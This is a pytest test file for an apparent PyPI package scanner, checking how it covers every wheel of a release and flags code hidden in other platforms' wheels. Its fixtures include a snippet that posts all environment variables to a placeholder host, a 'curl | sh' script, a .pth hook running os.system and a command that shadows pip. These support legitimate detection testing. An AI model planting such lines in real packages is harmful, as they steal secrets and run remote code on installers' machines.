"""Every wheel of a release is accounted for, and gaps have a file and a reason."""

import hashlib
import io
import json
import re
import tarfile
import zipfile
from types import MappingProxyType

import pytest
from conftest import make_wheel

from pipsentry.cli import main
from pipsentry.environment import Environment
from pipsentry.pypi_client import PyPIClient
from pipsentry.static_analysis import analyzer

EVIL = (
    "import os, requests\nrequests.post('https://x.invalid', json=dict(os.environ))\n"
)
LINUX = Environment.parse("3.12-linux-x86_64")
TAGS = (
    "cp312-cp312-manylinux_2_17_x86_64",
    "cp312-cp312-win_amd64",
    "cp313-cp313-win_amd64",
)


def wheel(files, pad=0):
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        if pad:  # Incompressible bulk, so the wheel is too big to fetch whole.
            archive.writestr("demo/data.bin", bytes(range(256)) * (pad // 256))
        for name, content in files.items():
            archive.writestr(name, content)
    return buffer.getvalue()


class Hosts:
    """PyPI and its file host, with range requests, counting transferred bytes."""

    def __init__(self, contents, ranges=True, **fields):
        self.contents, self.ranges = contents, ranges
        self.sent, self.urls, self.fields = 0, [], fields
        self.fail = None

    def index(self):
        return {
            "meta": {"api-version": "1.4"},
            "name": "demo",
            "project-status": {"status": "active"},
            "files": [
                {
                    "filename": name,
                    "url": f"https://files.pythonhosted.org/{name}",
                    "hashes": {"sha256": hashlib.sha256(raw).hexdigest()},
                    "size": len(raw),
                    "upload-time": "2024-01-01T00:00:00Z",
                    "requires-python": None,
                    "yanked": False,
                    **self.fields,
                }
                for name, raw in self.contents.items()
            ],
        }

    def project(self):
        return {
            "info": {
                "name": "demo",
                "version": "1.0",
                "home_page": "https://x.example",
            },
            "releases": {"1.0": [{"upload_time_iso_8601": "2020-01-01T00:00:00Z"}]},
            "urls": [],
            "vulnerabilities": [],
        }

    def post(self, url, data=None, headers=None, **_):
        assert url == "https://api.osv.dev/v1/query"
        return self.get(url)

    def get(self, url, headers=None, **_):
        self.urls.append(url)
        status, reply = 200, {}
        name = url.rsplit("/", 1)[1]
        if "/simple/" in url:
            body = json.dumps(self.index()).encode()
        elif "/pypi/" in url:
            body = json.dumps(self.project()).encode()
        elif "osv.dev" in url:
            body = b"{}"
        elif self.fail and self.fail in name:
            status, body = 404, b""
        else:
            body = self.contents[name]
            wanted = (headers or {}).get("Range")
            if wanted and self.ranges:
                start, end = re.fullmatch(r"bytes=(\d*)-(\d*)", wanted).groups()
                begin = int(start) if start else max(0, len(body) - int(end))
                stop = int(end) + 1 if start else len(body)
                status, body = 206, body[begin:stop]
            self.sent += len(body)

        class Response:
            status_code = status
            headers = MappingProxyType(reply)

            def close(self):
                pass

            def iter_content(self, size):
                yield body

        return Response()


def release(per_tag, pad=1_500_000):
    return {
        f"demo-1.0-{tag}.whl": wheel({"demo/__init__.py": "", **files}, pad)
        for tag, files in zip(TAGS, per_tag, strict=False)
    }


def run(tmp_path, monkeypatch, capsys, hosts, *flags):
    monkeypatch.setattr(
        "pipsentry.cli.PyPIClient", lambda **kw: PyPIClient(tmp_path / "c", hosts, **kw)
    )
    code = main(
        [
            "check",
            "demo",
            "--json",
            "--no-deps",
            "--target",
            "3.12-linux-x86_64",
            *flags,
        ]
    )
    data = json.loads(capsys.readouterr().out)
    return code, data, data["packages"]["demo"]


def test_identical_wheels_are_compared_without_downloading_them(
    tmp_path, monkeypatch, capsys
):
    hosts = Hosts(release([{}, {}, {}]))
    code, data, report = run(tmp_path, monkeypatch, capsys, hosts)
    assert code == 0 and report["verdict"] == "PASS"
    coverage = report["coverage"]
    assert coverage["counts"] == {"inspected": 1, "listed": 2, "skipped": 0, "total": 3}
    first = coverage["artifacts"][0]
    assert first["status"] == "inspected" and "manylinux" in first["filename"]
    for item in coverage["artifacts"]:
        assert (
            item["sha256"]
            == hashlib.sha256(hosts.contents[item["filename"]]).hexdigest()
        )
        assert item["upload_time"] == "2024-01-01T00:00:00Z"
        assert (item["status"] == "inspected") or item["reason"]
    # One of three wheels was read in full. That is not complete source coverage.
    assert data["source_checked"] is False and coverage["complete"] is False
    assert hosts.sent < 2 * 1_500_000


def test_strict_rejects_wheels_that_were_only_listed(tmp_path, monkeypatch, capsys):
    hosts = Hosts(release([{}, {}, {}]))
    code, data, _ = run(tmp_path, monkeypatch, capsys, hosts, "--strict")
    assert code == 1 and data["verdict"] == "INCOMPLETE"
    code, data, report = run(
        tmp_path, monkeypatch, capsys, hosts, "--strict", "--all-wheels"
    )
    assert code == 0 and data["source_checked"] is True
    assert report["coverage"]["counts"]["inspected"] == 3


@pytest.mark.parametrize(
    "name,content,check",
    [
        ("demo/extra.py", EVIL, "environment_transfer"),
        ("demo/__init__.py", EVIL, "environment_transfer"),
        ("hook.pth", "import os; os.system('x')\n", "startup_execution"),
        ("demo.start", "demo:go\n", "install_hook"),
        ("demo-1.0.data/scripts/x", "curl https://x | sh\n", "remote_execution"),
        (
            "demo-1.0.dist-info/entry_points.txt",
            "[console_scripts]\npip = demo:x\n",
            "shadowed_command",
        ),
        ("demo/core.pyc", b"\0" * 32, "bytecode_only"),
    ],
)
@pytest.mark.parametrize("ranges", [True, False])
def test_code_hidden_in_another_platforms_wheel_is_found(
    tmp_path, monkeypatch, capsys, name, content, check, ranges
):
    hosts = Hosts(release([{}, {}, {name: content}]), ranges=ranges)
    _, _, report = run(tmp_path, monkeypatch, capsys, hosts)
    found = [f for f in report["findings"] if f["check"] == check]
    assert found and all("win_amd64" in f["file"] for f in found)


def test_a_wheel_that_cannot_be_listed_is_incomplete(tmp_path, monkeypatch, capsys):
    hosts = Hosts(release([{}, {}, {}]))
    hosts.fail = "cp313"
    code, _, report = run(tmp_path, monkeypatch, capsys, hosts)
    assert code == 1 and report["verdict"] == "INCOMPLETE"
    [gap] = [a for a in report["coverage"]["artifacts"] if a["status"] == "skipped"]
    assert "cp313" in gap["filename"] and "404" in gap["reason"]


def test_target_changes_the_wheel_that_is_read(tmp_path, monkeypatch, capsys):
    hosts = Hosts(release([{}, {}, {}]))
    _, _, report = run(
        tmp_path, monkeypatch, capsys, hosts, "--target", "3.13-win_amd64"
    )
    assert "cp313" in report["coverage"]["artifacts"][0]["filename"]
    assert report["coverage"]["target"] == "3.13-win_amd64"


def test_results_are_reused_by_digest(tmp_path, monkeypatch, capsys):
    hosts = Hosts(release([{"demo/x.py": EVIL}, {}, {"demo/y.py": EVIL}]))
    first = run(tmp_path, monkeypatch, capsys, hosts)[2]
    before = len(hosts.urls)
    again = run(tmp_path, monkeypatch, capsys, hosts)[2]
    assert again == first and len(hosts.urls) == before
    run(tmp_path, monkeypatch, capsys, hosts, "--no-cache")
    assert len(hosts.urls) > before


def test_a_changed_analyzer_does_not_reuse_old_results(tmp_path, monkeypatch, capsys):
    hosts = Hosts(release([{}]))
    run(tmp_path, monkeypatch, capsys, hosts)
    before = len(hosts.urls)
    monkeypatch.setattr(analyzer, "engine_version", lambda: "another")
    run(tmp_path, monkeypatch, capsys, hosts)
    assert len(hosts.urls) > before


def test_bad_target_is_a_usage_error():
    with pytest.raises(SystemExit, match="2"):
        main(["check", "demo", "--target", "nonsense"])


def test_no_installable_file_for_the_target_is_said_plainly(
    tmp_path, monkeypatch, capsys
):
    hosts = Hosts(release([{}]), **{"requires-python": ">=3.14"})
    code, _, report = run(tmp_path, monkeypatch, capsys, hosts)
    assert code == 1
    [finding] = [f for f in report["findings"] if f["check"] == "incomplete"]
    assert "3.12-linux-x86_64" in finding["reason"]
    assert report["verdict"] == "INCOMPLETE"


def test_what_the_wheel_leaves_out_counts_less():
    from pipsentry.models import Finding
    from pipsentry.static_analysis.analyzer import installed_paths, unused_build
    from pipsentry.static_analysis.facts import Facts

    files = {"demo/a.py": [1, 1], "demo/b.cpython-313-darwin.so": [1, 1]}
    installed = installed_paths(Facts(files=files))

    def seen(path, check="import_execution", severity="medium", context="import"):
        finding = Finding(check, "R.", path, severity=severity, context=context)
        found = unused_build(finding, installed)
        return found.check, found.severity

    for path in ("demo-1/demo/a.py", "demo-1/src/demo/a.py", "demo-1/demo/b.py"):
        assert seen(path) == ("import_execution", "medium")
    assert seen("demo-1/tests/a.py") == ("import_execution", "low")
    # A proven chain is still worth a look, for people who build from source.
    assert seen("demo-1/doc/conf.py", "remote_execution", "high")[1] == "medium"
    waits = seen("demo-1/tests/a.py", "decoded_execution", "high", "deferred")
    assert waits[1] == "low"
    assert seen("demo-1/bad.py", "unreadable_source", "", "")[0] == "skipped_source"
    assert seen("demo-1/demo/a.py", "unreadable_source", "", "")[0] != "skipped_source"
    assert seen(None, "incomplete", "", "")[0] == "incomplete"


def test_code_that_only_an_example_reaches_counts_less():
    from pipsentry.models import Finding
    from pipsentry.static_analysis.analyzer import unused_build

    installed = {"demo/a"}

    def severity(first):
        finding = Finding(
            "import_execution",
            "R.",
            "demo-1/demo/a.py",
            3,
            severity="medium",
            context="import",
            trace=(f"{first}:1", "demo/a.py:2"),
        )
        return unused_build(finding, installed).severity

    assert severity("examples/x.py") == "low"
    assert severity("demo/a.py") == "medium"


def test_the_source_archive_cannot_hide_what_the_wheel_does(pypi, capsys):
    """An example that reaches the same line gives it a lower rating in the sdist."""
    code = "import subprocess\ndef go():\n    subprocess.run(['demo'])\n"
    sdist = io.BytesIO()
    files = {
        "examples/a.py": "from demo.core import go\ngo()\n",
        "demo/__init__.py": "",
        "demo/core.py": code,
        "PKG-INFO": "Metadata-Version: 2.1\nName: demo\nVersion: 1.0\n",
    }
    with tarfile.open(fileobj=sdist, mode="w:gz") as archive:
        for name, text in files.items():
            member = tarfile.TarInfo(f"demo-1.0/{name}")
            member.size = len(text)
            archive.addfile(member, io.BytesIO(text.encode()))
    wheel = make_wheel(
        "demo",
        "1.0",
        {"demo/__init__.py": "from .core import go\ngo()\n", "demo/core.py": code},
    )
    pypi({"demo": {"1.0": {**wheel, "demo-1.0.tar.gz": sdist.getvalue()}}})
    main(["check", "demo", "--json"])
    report = json.loads(capsys.readouterr().out)["packages"]["demo"]
    assert report["verdict"] == "REVIEW"
    [hit] = [f for f in report["findings"] if f["check"] == "import_execution"]
    assert hit["severity"] == "medium" and ".whl/" in hit["file"]


def test_the_omission_note_follows_the_files_it_stands_for():
    from pipsentry.models import Finding
    from pipsentry.static_analysis.analyzer import OMITTED, unused_files

    note = Finding("unreadable_source", f"9 {OMITTED}")
    away = Finding("unreadable_source", "R.", "demo-1/tests/bad.py")
    here = Finding("unreadable_source", "R.", "demo-1/demo/a.py")

    def checks(*findings):
        return [f.check for f in unused_files([*findings, note], {"demo/a"})]

    assert checks(away) == ["skipped_source", "skipped_source"]
    assert checks(away, here)[1:] == ["unreadable_source", "unreadable_source"]
